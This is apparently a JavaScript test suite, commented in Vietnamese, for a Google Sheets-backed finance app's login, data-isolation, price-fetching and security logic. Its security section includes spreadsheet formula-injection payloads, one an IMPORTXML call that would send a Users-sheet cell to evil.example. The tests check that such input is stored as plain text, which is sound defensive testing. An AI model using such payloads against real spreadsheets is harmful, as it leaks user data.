/* Kiểm thử backend Code.gs với Google Sheet giả lập (chạy: node tests/gas.test.js) */
const fs = require('fs'); const vm = require('vm'); const crypto = require('crypto'); const path = require('path');
// Giả lập cách Google Sheet xử lý chuỗi: '=...' / '+...' / '-...' / '@...' thành CÔNG THỨC; dấu ' đầu = lưu nguyên văn
const FORMULAS = [];
function writeCell(x) {
  if (typeof x === 'string' && x.startsWith("'")) return x.slice(1);
  if (typeof x === 'string' && /^[=+@]/.test(x) && x.length > 1) { FORMULAS.push(x); return { formula: x }; }
  if (typeof x === 'string' && /^-[^\d.]/.test(x)) { FORMULAS.push(x); return { formula: x }; }
  return x;
}
function readCell(v) { if (v === undefined) return ''; if (v && v.formula) return '#EVALUATED'; return v; }
function makeSheet(name) {
  const sh = { name, data: [], maxRows: 1000, maxCols: 26, formats: {} };
  const ensure = (r, c) => { while (sh.data.length < r) sh.data.push([]); sh.data.forEach((row) => { while (row.length < c) row.push(''); }); };
  sh.getName = () => name;
  sh.getLastRow = () => { for (let i = sh.data.length - 1; i >= 0; i--) if (sh.data[i].some((v) => v !== '' && v !== null)) return i + 1; return 0; };
  sh.getLastColumn = () => sh.data.reduce((m, r) => { let c = 0; r.forEach((v, i) => { if (v !== '') c = i + 1; }); return Math.max(m, c); }, 0);
  sh.getMaxRows = () => sh.maxRows; sh.getMaxColumns = () => sh.maxCols;
  sh.insertRowsAfter = (_, n) => { sh.maxRows += n; };
  sh.insertColumnsAfter = (_, n) => { sh.maxCols += n; };
  sh.setFrozenRows = () => {};
  sh.getRange = (r, c, nr = 1, nc = 1) => {
    if (r + nr - 1 > sh.maxRows) throw new Error('Range ngoài kích thước sheet');
    const rg = {
      getValues: () => { ensure(r + nr - 1, c + nc - 1); const out = []; for (let i = 0; i < nr; i++) out.push(sh.data[r - 1 + i].slice(c - 1, c - 1 + nc).map(readCell)); return out; },
      setValues: (v) => { if (v.length !== nr || v[0].length !== nc) throw new Error('Sai kích thước setValues ' + v.length + 'x' + v[0].length + ' vs ' + nr + 'x' + nc); ensure(r + nr - 1, c + nc - 1); v.forEach((row, i) => row.forEach((x, j) => { sh.data[r - 1 + i][c - 1 + j] = writeCell(x); })); return rg; },
      setValue: (x) => { ensure(r, c); sh.data[r - 1][c - 1] = writeCell(x); return rg; },
      clearContent: () => { ensure(r + nr - 1, c + nc - 1); for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++) sh.data[r - 1 + i][c - 1 + j] = ''; return rg; },
      setNumberFormat: () => rg, setFontWeight: () => rg, setBackground: () => rg,
    };
    return rg;
  };
  sh.getDataRange = () => sh.getRange(1, 1, Math.max(1, sh.getLastRow()), Math.max(1, sh.getLastColumn()));
  return sh;
}
const sheets = {};
const ss = { getName: () => 'Test DB', getUrl: () => 'x', getSheetByName: (n) => sheets[n] || null, insertSheet: (n) => (sheets[n] = makeSheet(n)) };
const cache = {}; const triggers = []; const fetched = []; const props = {}; const mails = [];
const TYGIA = `<html><head><title>Tỷ giá USD chợ đen hôm nay 27-11-2026</title></head><body><nav>giá usd chợ đen</nav>
<table><tr><td>Vietcombank</td><td>25,600</td><td>26,010</td></tr></table>
<h2><a href="/">Gi&aacute; đô la chợ đen</a></h2><table><tr><th></th><th>Mua vào</th><th>Bán ra</th></tr>
<tr><td><a href="/">USD ch&#7907; đen</a></td><td>26,460<span class="up">60</span></td><td>26,560<span class="up">70</span></td></tr></table>
<table><tr><td>Vàng SJC</td><td>150,000<span class="down">-1,000</span></td><td>153,000<span>1,000</span></td></tr><tr><td>Vàng nhẫn</td><td>148,000</td><td>151,030</td></tr></table></body></html>`;
function FIXTURES(url, o) {
  if (url.includes('tygiausd.org/ngoaite')) return [200, TYGIA.replace(/<table><tr><td>Vàng SJC[\s\S]*?<\/table>/, '')]; // trang USD không có bảng vàng
  if (url.includes('tygiausd.org')) return [200, TYGIA];
  if (url.includes('kbsec') && url.includes('/FPT/')) return [200, JSON.stringify({ symbol: 'FPT', data_day: [{ t: '2026-11-26 00:00', c: '103500' }, { t: '2026-11-27 00:00', c: '104500' }] })];
  if (url.includes('kbsec')) return [500, 'err'];
  if (url.includes('vietcap') && o.payload.includes('VNM')) return [200, JSON.stringify([{ symbol: 'VNM', c: [60.8, 61.2], t: [1764115200, 1764201600] }])];
  if (url.includes('vietcap')) return [403, 'no'];
  if (url.includes('vndirect')) return [200, JSON.stringify({ data: [] })];
  return [404, 'nf'];
}
const ctx = {
  SpreadsheetApp: { getActiveSpreadsheet: () => ss, openById: () => ss },
  PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => (k in props ? props[k] : null), setProperty: (k, v) => { props[k] = v; } }) },
  CacheService: { getScriptCache: () => ({ get: (k) => cache[k] || null, put: (k, v) => { cache[k] = v; }, remove: (k) => { delete cache[k]; } }) },
  LockService: { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) },
  ContentService: { MimeType: { JSON: 'json' }, createTextOutput: (s) => ({ s, setMimeType() { return this; } }) },
  Utilities: {
    getUuid: () => crypto.randomUUID(),
    DigestAlgorithm: { SHA_256: 'sha256' }, Charset: { UTF_8: 'utf8' },
    computeDigest: (alg, s) => Array.from(crypto.createHash('sha256').update(s, 'utf8').digest()).map((b) => (b > 127 ? b - 256 : b)),
    computeHmacSha256Signature: (v, k) => Array.from(crypto.createHmac('sha256', k).update(v, 'utf8').digest()).map((b) => (b > 127 ? b - 256 : b)),
    base64Encode: (b) => Buffer.from(b.map((x) => (x + 256) % 256)).toString('base64'),
    formatDate: (d) => d.toISOString().slice(0, 10),
  },
  Session: { getScriptTimeZone: () => 'Asia/Ho_Chi_Minh' },
  ScriptApp: { getProjectTriggers: () => [], deleteTrigger: () => {}, newTrigger: () => { const b = { timeBased: () => b, everyDays: () => b, atHour: () => b, inTimezone: () => b, create: () => (triggers.push(1), b) }; return b; } },
  UrlFetchApp: { fetch: (url, o) => { fetched.push(url); const r = FIXTURES(url, o); return { getResponseCode: () => r[0], getContentText: () => r[1] }; } },
  Logger: { log: () => {} },
  MailApp: { sendEmail: (o) => { mails.push(o); } },
  console,
};
vm.createContext(ctx);
vm.runInContext(fs.readFileSync(path.join(__dirname, '../apps-script/Code.gs'), 'utf8'), ctx);
const call = (p) => JSON.parse(ctx.doPost({ postData: { contents: JSON.stringify(p) } }).s);
let fails = 0;
const ok = (c, m) => { if (!c) { fails++; console.log('FAIL', m); } else console.log('ok  ', m); };

ctx.setup();
ok(call({ action: 'ping' }).ok, 'ping');
const r1 = call({ action: 'register', email: 'A@x.com', password: 'secret1', name: 'A' });
ok(r1.ok && r1.token, 'đăng ký A');
ok(!call({ action: 'register', email: 'a@x.com', password: 'secret1' }).ok, 'không đăng ký trùng email');
ok(!call({ action: 'login', email: 'a@x.com', password: 'sai' }).ok, 'sai mật khẩu bị từ chối');
const r2 = call({ action: 'login', email: 'a@x.com', password: 'secret1' });
ok(r2.ok, 'đăng nhập A');
const rb = call({ action: 'register', email: 'b@x.com', password: 'secret2' });
const tA = r2.token, tB = rb.token;
ok(!call({ action: 'load' }).ok, 'load không token bị từ chối');
const demo = require('./fixtures/excel-sample.json');
const ops = Object.keys(demo).map((t) => ({ op: 'replace', table: t, rows: demo[t] }));
const rr = call({ action: 'batch', token: tA, ops });
ok(rr.ok, 'nạp dữ liệu mẫu cho A ' + (rr.error || ''));
const la = call({ action: 'load', token: tA });
ok(la.tables.Transactions.length === demo.Transactions.length, 'A đọc lại đủ giao dịch: ' + la.tables.Transactions.length);
ok(call({ action: 'load', token: tB }).tables.Transactions.length === 0, 'B không thấy dữ liệu của A');
call({ action: 'save', token: tB, table: 'Transactions', rows: [{ id: 't1', date: '2026-01-02', account: 'X', direction: 'Cash Out', amount: 5000 }] });
call({ action: 'save', token: tA, table: 'Transactions', rows: [{ id: 't00001', date: '2026-08-24', account: 'Tài khoản A (chi tiêu)', direction: 'Cash Out', amount: 999, item: 'Ăn ngoài', group: 'Ăn uống' }, { id: 'newA', date: '2026-12-01', amount: 1, direction: 'Cash In' }, { id: 'newA', date: '2026-12-02', amount: 2, direction: 'Cash In' }] });
const la2 = call({ action: 'load', token: tA }).tables.Transactions;
ok(la2.find((t) => t.id === 't00001').amount === 999, 'cập nhật giao dịch có sẵn');
ok(la2.filter((t) => t.id === 'newA').length === 1 && la2.find((t) => t.id === 'newA').amount === 2, 'id trùng trong 1 lần lưu chỉ tạo 1 dòng');
ok(typeof la2[0].date === 'string' && la2[0].date.length === 10, 'ngày trả về dạng chuỗi');
call({ action: 'remove', token: tA, table: 'Transactions', ids: ['t00002', 't00003'] });
ok(call({ action: 'load', token: tA }).tables.Transactions.length === demo.Transactions.length - 1, 'xóa 2 giao dịch');
ok(call({ action: 'load', token: tB }).tables.Transactions.length === 1, 'dữ liệu B còn nguyên');
const big = Array.from({ length: 40 }, (_, i) => ({ id: 't' + String(i + 10).padStart(5, '0'), date: '2026-09-01', amount: i, direction: 'Cash Out' }));
call({ action: 'save', token: tA, table: 'Transactions', rows: big });
ok(call({ action: 'load', token: tA }).tables.Transactions.find((t) => t.id === 't00020').amount === 10, 'cập nhật hàng loạt > 30 dòng');
ok(call({ action: 'changePassword', token: tB, oldPassword: 'secret2', newPassword: 'newpass' }).ok, 'đổi mật khẩu B');
ok(call({ action: 'login', email: 'b@x.com', password: 'newpass' }).ok, 'đăng nhập bằng mật khẩu mới');
ok(call({ action: 'logout', token: tA }).ok && !call({ action: 'load', token: tA }).ok, 'đăng xuất vô hiệu token');
ok(!JSON.stringify(sheets.Users.data).includes('secret1'), 'không lưu mật khẩu dạng rõ');
// ---- giá thị trường
ok(triggers.length === 2, 'setup tạo 2 lịch cập nhật giá mỗi ngày');
const tb = call({ action: 'login', email: 'b@x.com', password: 'newpass' }).token;
call({ action: 'save', token: tb, table: 'Instruments', rows: [{ id: 'VNM', code: 'VNM', kind: 'stock', auto_price: 1, asset_class: 'Cổ phiếu & quỹ' }, { id: 'E1VFVN30', code: 'E1VFVN30', kind: 'stock', auto_price: 1 }, { id: 'XYZ', code: 'XYZ', kind: 'stock', auto_price: 0 }] });
const rm = call({ action: 'refreshMarket', token: tb, codes: ['FPT', 'bad code!'] });
ok(rm.ok, 'refreshMarket chạy ' + (rm.error || ''));
const L = {}; (rm.market.latest || []).forEach((r) => { L[r.code] = r; });
ok(L.USD && L.USD.buy === 26460 && L.USD.sell === 26560, 'USD chợ đen 26.460 / 26.560 (bỏ qua bảng ngân hàng & tiêu đề)');
ok(L.SJC && L.SJC.buy === 150000000 && L.SJC.sell === 153000000, 'vàng SJC theo lượng, bỏ qua số thay đổi');
ok(L.GOLD_RING && L.GOLD_RING.sell === 151030000, 'vàng nhẫn');
ok(L.FPT && L.FPT.price === 104500 && L.FPT.date === '2026-11-27' && L.FPT.source === 'KBS', 'FPT từ KBS, lấy phiên mới nhất');
ok(L.VNM && L.VNM.price === 61200 && L.VNM.source === 'Vietcap', 'VNM dự phòng Vietcap, quy đổi nghìn đồng');
ok(!L.E1VFVN30 && rm.result.errors.some((e) => e.startsWith('E1VFVN30')), 'mã lỗi được báo, không ghi giá sai');
ok(!L.XYZ && !fetched.some((u) => u.includes('XYZ')), 'mã tắt tự động không cập nhật');
ok(!fetched.some((u) => u.includes('bad')), 'mã không hợp lệ bị bỏ qua');
const again = call({ action: 'refreshMarket', token: tb, codes: ['FPT'] });
ok(again.throttled, 'gọi lại ngay bị giới hạn tần suất');
ctx.updateMarketPrices({ triggerUid: 1 });
ok(sheets.MarketHistory.getLastRow() - 1 === 5, 'lịch sử: mỗi mã 1 dòng / ngày, chạy lại không nhân đôi (' + (sheets.MarketHistory.getLastRow() - 1) + ')');
const ld = call({ action: 'load', token: tb });
ok(ld.market && ld.market.latest.length === 5 && ld.market.history.length === 5, 'load trả kèm giá thị trường');
ok(!call({ action: 'refreshMarket' }).ok, 'refreshMarket cần đăng nhập');

// ================================================================ BẢO MẬT
console.log('--- bảo mật');
const raw = (n) => JSON.stringify(sheets[n].data);
const tok2 = call({ action: 'login', email: 'b@x.com', password: 'newpass' }).token;
const evil = { id: 'evil1', date: '2026-01-01', direction: 'Cash Out', amount: 1, content: '=JOIN(",",Sessions!A:A)', note: '+IMPORTXML("http://evil.example/?"&Users!D2,"//a")', counterparty: '@SUM(1)', item: '-HYPERLINK("x")', group: '\t=1+1' };
FORMULAS.length = 0;
call({ action: 'save', token: tok2, table: 'Transactions', rows: [evil] });
const back = call({ action: 'load', token: tok2 }).tables.Transactions.find((t) => t.id === 'evil1');
ok(FORMULAS.length === 0, 'chuỗi = + - @ không bao giờ thành công thức trong Sheet (' + FORMULAS.join(' | ') + ')');
ok(back.content === evil.content && back.note === evil.note && back.counterparty === evil.counterparty && back.item === evil.item, 'đọc lại đúng nguyên văn nội dung người dùng nhập');
call({ action: 'replace', token: tok2, table: 'Settings', rows: [{ id: 'x', value: '=1+1' }] });
ok(FORMULAS.length === 0, 'replace cũng chặn công thức');
delete cache.reg_count;
const ev = call({ action: 'register', email: 'evil@x.com', password: 'secret9', name: '=Users!D2' });
ok(ev.ok && FORMULAS.length === 0 && call({ action: 'me', token: ev.token }).user.name === '=Users!D2', 'tên hiển thị dạng công thức được lưu nguyên văn');
ok(!call({ action: 'register', email: '=x@y.com', password: 'secret9' }).ok, 'email bắt đầu bằng = bị từ chối');
ok(!raw('Sessions').includes(ev.token) && !raw('Sessions').includes(tok2), 'Sheet Sessions không chứa token gốc (chỉ mã băm)');
ok(sheets.Users.data.slice(1).filter((r) => r[0]).every((r) => String(r[3]).startsWith('v2$')), 'mật khẩu băm dạng v2 (HMAC + PEPPER)');
ok(props.PEPPER && !raw('Users').includes(props.PEPPER), 'khoá PEPPER chỉ nằm trong Script Properties');
// người dùng cũ v1 tự nâng cấp
const v1salt = 'salt-old'; sheets.Users.getRange(sheets.Users.getLastRow() + 1, 1, 1, 7).setValues([['u_old', 'old@x.com', 'Old', ctx.hash_('oldpass', v1salt), v1salt, '', '']]);
ok(call({ action: 'login', email: 'old@x.com', password: 'oldpass' }).ok, 'tài khoản mật khẩu cũ (v1) vẫn đăng nhập được');
ok(String(sheets.Users.data.find((r) => r[0] === 'u_old')[3]).startsWith('v2$') && call({ action: 'login', email: 'old@x.com', password: 'oldpass' }).ok, 'mật khẩu v1 tự nâng cấp lên v2');
// bảng hệ thống / tên bảng lạ
['Users', 'Sessions', 'MarketPrices', '__proto__', 'constructor', 'toString'].forEach((t) => {
  ok(!call({ action: 'save', token: tok2, table: t, rows: [{ id: 'x' }] }).ok && !call({ action: 'replace', token: tok2, table: t, rows: [] }).ok && !call({ action: 'remove', token: tok2, table: t, ids: ['x'] }).ok, 'không ghi được bảng "' + t + '"');
});
ok(!call({ action: 'batch', token: tok2, ops: [{ op: 'save', table: 'Users', rows: [{ id: 'x' }] }] }).ok, 'batch không ghi được bảng Users');
// không sửa được dữ liệu người khác dù trùng id
const before = JSON.stringify(call({ action: 'load', token: tb }).tables.Transactions);
call({ action: 'save', token: ev.token, table: 'Transactions', rows: [{ id: 't1', amount: 1 }, { id: 'evil1', amount: 2 }] });
call({ action: 'remove', token: ev.token, table: 'Transactions', ids: ['t1', 'evil1'] });
call({ action: 'replace', token: ev.token, table: 'Transactions', rows: [] });
const after = JSON.stringify(call({ action: 'load', token: tb }).tables.Transactions); if (after !== before) console.log('DIFF', before.length, after.length, before.slice(0,300), '||', after.slice(0,300));
ok(after === before, 'tài khoản khác không sửa/xoá được dữ liệu của B (trùng id)');
// giới hạn
ok(!call({ action: 'batch', token: tok2, ops: Array.from({ length: 41 }, () => ({ op: 'save', table: 'Budget', rows: [] })) }).ok, 'tối đa 40 thao tác / lần');
ok(!call({ action: 'save', token: tok2, table: 'Budget', rows: Array.from({ length: 5001 }, (_, i) => ({ id: 'b' + i })) }).ok, 'tối đa 5000 dòng / lần');
ok(!call({ action: 'save', token: tok2, table: 'Budget', rows: [{ id: 'x'.repeat(81) }] }).ok, 'id quá dài bị từ chối');
call({ action: 'save', token: tok2, table: 'Transactions', rows: [{ id: 'long', content: 'a'.repeat(5000) }] });
ok(call({ action: 'load', token: tok2 }).tables.Transactions.find((t) => t.id === 'long').content.length === 2000, 'ô chữ cắt còn 2000 ký tự');
ok(!JSON.parse(ctx.doPost({ postData: { contents: JSON.stringify({ action: 'ping', pad: 'x'.repeat(3000001) }) } }).s).ok, 'yêu cầu > 3MB bị từ chối');
ok(!call({ action: 'load', token: 'x'.repeat(500) }).ok && !call({ action: 'load', token: { a: 1 } }).ok, 'token sai kiểu / quá dài bị từ chối');
// khoá API
props.API_KEY = 'k-123';
ok(call({ action: 'ping' }).code === 'FORBIDDEN', 'có API_KEY: gọi thẳng Apps Script không kèm khoá bị chặn');
ok(call({ action: 'ping', _key: 'k-12' }).code === 'FORBIDDEN', 'sai khoá bị chặn');
ok(call({ action: 'ping', _key: 'k-123' }).ok, 'đúng khoá đi qua');
delete props.API_KEY;
// đóng đăng ký
props.ALLOW_REGISTER = 'false'; delete cache.reg_count;
ok(!call({ action: 'register', email: 'new1@x.com', password: 'secret9' }).ok, 'ALLOW_REGISTER=false chặn đăng ký mới');
delete props.ALLOW_REGISTER;
delete cache.reg_count; let n = 0; for (let i = 0; i < 12; i++) if (call({ action: 'register', email: 'spam' + i + '@x.com', password: 'secret9' }).ok) n++;
ok(n === 10, 'tối đa 10 đăng ký mới mỗi giờ (' + n + ')');
// đổi mật khẩu đăng xuất thiết bị khác
const s1 = call({ action: 'login', email: 'evil@x.com', password: 'secret9' }).token;
const s2 = call({ action: 'login', email: 'evil@x.com', password: 'secret9' }).token;
call({ action: 'changePassword', token: s1, oldPassword: 'secret9', newPassword: 'secret10' });
ok(call({ action: 'load', token: s1 }).ok && !call({ action: 'load', token: s2 }).ok, 'đổi mật khẩu: giữ phiên hiện tại, đăng xuất phiên khác');
// sai mật khẩu nhiều lần
for (let i = 0; i < 10; i++) call({ action: 'login', email: 'evil@x.com', password: 'wrong' });
ok(/quá nhiều/.test(call({ action: 'login', email: 'evil@x.com', password: 'secret10' }).error), 'khoá đăng nhập sau 10 lần sai');
delete cache['fail_evil@x.com'];
// xoá tài khoản
ok(!call({ action: 'deleteAccount', token: s1, password: 'sai' }).ok, 'xoá tài khoản cần đúng mật khẩu');
ok(call({ action: 'deleteAccount', token: s1, password: 'secret10' }).ok, 'xoá tài khoản');
ok(!call({ action: 'load', token: s1 }).ok && !call({ action: 'login', email: 'evil@x.com', password: 'secret10' }).ok && !raw('Users').includes('evil@x.com') && !sheets.Transactions.data.some((r) => r[0] === ev.user.user_id), 'tài khoản, phiên và dữ liệu đã bị xoá hết');
ok(!/Bảng không tồn tại: |Hành động không hỗ trợ: /.test(JSON.stringify(call({ action: 'hack', token: tb }))), 'thông báo lỗi không phản chiếu dữ liệu đầu vào');

// ================================================================ QUÊN MẬT KHẨU
console.log('--- quên mật khẩu');
const clr = () => Object.keys(cache).filter((k) => /^rst|^fail_|^reg_/.test(k)).forEach((k) => delete cache[k]);
clr(); delete cache.reg_count;
const fu = call({ action: 'register', email: 'forget@x.com', password: 'oldpass1', name: '<b>Lan</b>' });
const fOther = call({ action: 'login', email: 'forget@x.com', password: 'oldpass1' }).token;
mails.length = 0;
const nf = call({ action: 'forgotPassword', email: 'nobody@x.com' });
ok(nf.ok && mails.length === 0, 'email chưa đăng ký: trả lời giống hệt, không gửi mail');
const fp = call({ action: 'forgotPassword', email: 'Forget@x.com' });
ok(fp.ok && fp.message === nf.message && mails.length === 1 && mails[0].to === 'forget@x.com', 'email đã đăng ký: gửi mã tới đúng địa chỉ, cùng câu trả lời');
const code = (mails[0].body.match(/: ([A-Z2-9]{10})\n/) || [])[1];
ok(code && mails[0].htmlBody.includes(code), 'email chứa mã tạm 10 ký tự');
ok(mails[0].htmlBody.includes('&lt;b&gt;Lan') && !mails[0].htmlBody.includes('<b>Lan'), 'tên trong email được escape (chống chèn HTML)');
ok(!JSON.stringify(cache).includes(code) && !raw('Users').includes(code), 'mã tạm không lưu dạng rõ');
ok(/1 phút/.test(call({ action: 'forgotPassword', email: 'forget@x.com' }).error) && mails.length === 1, 'gửi lại ngay bị chặn (đợi 1 phút)');
ok(call({ action: 'login', email: 'forget@x.com', password: 'oldpass1' }).ok, 'mật khẩu cũ vẫn dùng được khi chưa đổi');
ok(!call({ action: 'login', email: 'forget@x.com', password: ((code[0] === 'Z' ? 'y' : 'z') + code.slice(1)).toLowerCase() }).ok, 'mã sai bị từ chối');
const lc = call({ action: 'login', email: 'forget@x.com', password: code.toLowerCase() });
ok(lc.ok && lc.mustChangePassword === true, 'đăng nhập bằng mã tạm → bắt buộc đổi mật khẩu');
ok(!call({ action: 'load', token: fOther }).ok, 'đăng nhập bằng mã tạm đăng xuất mọi phiên cũ');
const ld2 = call({ action: 'load', token: lc.token });
ok(!ld2.ok && /^MUST_CHANGE:/.test(ld2.error), 'chưa đổi mật khẩu: không đọc được dữ liệu');
ok(/^MUST_CHANGE:/.test(call({ action: 'save', token: lc.token, table: 'Budget', rows: [{ id: 'b1' }] }).error), 'chưa đổi mật khẩu: không ghi được dữ liệu');
ok(call({ action: 'me', token: lc.token }).mustChangePassword === true, 'me báo cần đổi mật khẩu');
delete cache['mc_' + fu.user.user_id];
ok(/^MUST_CHANGE:/.test(call({ action: 'load', token: lc.token }).error), 'vẫn bắt đổi mật khẩu dù bộ nhớ đệm mất (đọc cờ trong Sheet)');
ok(!call({ action: 'login', email: 'forget@x.com', password: code }).ok, 'mã tạm chỉ dùng được 1 lần');
ok(!call({ action: 'setNewPassword', token: lc.token, newPassword: '123' }).ok, 'mật khẩu mới quá ngắn bị từ chối');
ok(call({ action: 'setNewPassword', token: lc.token, newPassword: 'brandnew9' }).ok, 'đặt mật khẩu mới');
ok(call({ action: 'load', token: lc.token }).ok, 'đặt xong: dùng app bình thường với phiên hiện tại');
ok(call({ action: 'login', email: 'forget@x.com', password: 'brandnew9' }).ok && !call({ action: 'login', email: 'forget@x.com', password: 'oldpass1' }).ok, 'mật khẩu mới được lưu, mật khẩu cũ hết hiệu lực');
ok(String(sheets.Users.data.find((r) => r[1] === 'forget@x.com')[7]) === '', 'cờ bắt đổi mật khẩu đã xoá');
ok(!call({ action: 'setNewPassword', token: lc.token, newPassword: 'another99' }).ok, 'không đặt mật khẩu không cần mật khẩu cũ khi không ở trạng thái quên');
// đoán mã: tối đa 5 lần
clr(); mails.length = 0; call({ action: 'forgotPassword', email: 'forget@x.com' });
const code2 = (mails[0].body.match(/: ([A-Z2-9]{10})\n/) || [])[1];
for (let i = 0; i < 5; i++) call({ action: 'login', email: 'forget@x.com', password: 'WRONGCODE' + i });
delete cache['fail_forget@x.com'];
ok(!call({ action: 'login', email: 'forget@x.com', password: code2 }).ok, 'sau 5 lần đoán sai, mã bị huỷ');
// mã hết hạn
clr(); mails.length = 0; call({ action: 'forgotPassword', email: 'forget@x.com' });
const code3 = (mails[0].body.match(/: ([A-Z2-9]{10})\n/) || [])[1];
const rk = Object.keys(cache).find((k) => /^rst_[0-9a-f]{64}$/.test(k)); const rv = JSON.parse(cache[rk]); rv.exp = Date.now() - 1; cache[rk] = JSON.stringify(rv);
ok(!call({ action: 'login', email: 'forget@x.com', password: code3 }).ok, 'mã quá 30 phút hết hiệu lực');
// đổi mật khẩu thường thì mã tạm đang chờ bị huỷ
clr(); mails.length = 0; call({ action: 'forgotPassword', email: 'forget@x.com' });
const code4 = (mails[0].body.match(/: ([A-Z2-9]{10})\n/) || [])[1];
const tk = call({ action: 'login', email: 'forget@x.com', password: 'brandnew9' }).token;
call({ action: 'changePassword', token: tk, oldPassword: 'brandnew9', newPassword: 'brandnew10' });
ok(!call({ action: 'login', email: 'forget@x.com', password: code4 }).ok, 'đổi mật khẩu thường làm mã tạm đang chờ hết hiệu lực');
// giới hạn số lần gửi
clr(); mails.length = 0; let sent = 0;
for (let i = 0; i < 7; i++) { Object.keys(cache).filter((k) => k.startsWith('rstgap_')).forEach((k) => delete cache[k]); if (call({ action: 'forgotPassword', email: 'forget@x.com' }).ok) sent++; }
ok(sent === 5 && mails.length === 5, 'tối đa 5 mã / email / giờ (' + sent + ')');
ok(!call({ action: 'forgotPassword', email: 'bad' }).ok, 'email sai định dạng bị từ chối');
props.API_KEY = 'k'; ok(call({ action: 'forgotPassword', email: 'forget@x.com' }).code === 'FORBIDDEN', 'gọi thẳng Apps Script để gửi mail bị chặn khi có API_KEY'); delete props.API_KEY;

console.log(fails ? fails + ' lỗi' : 'Tất cả kiểm thử backend đạt');
process.exit(fails ? 1 : 0);
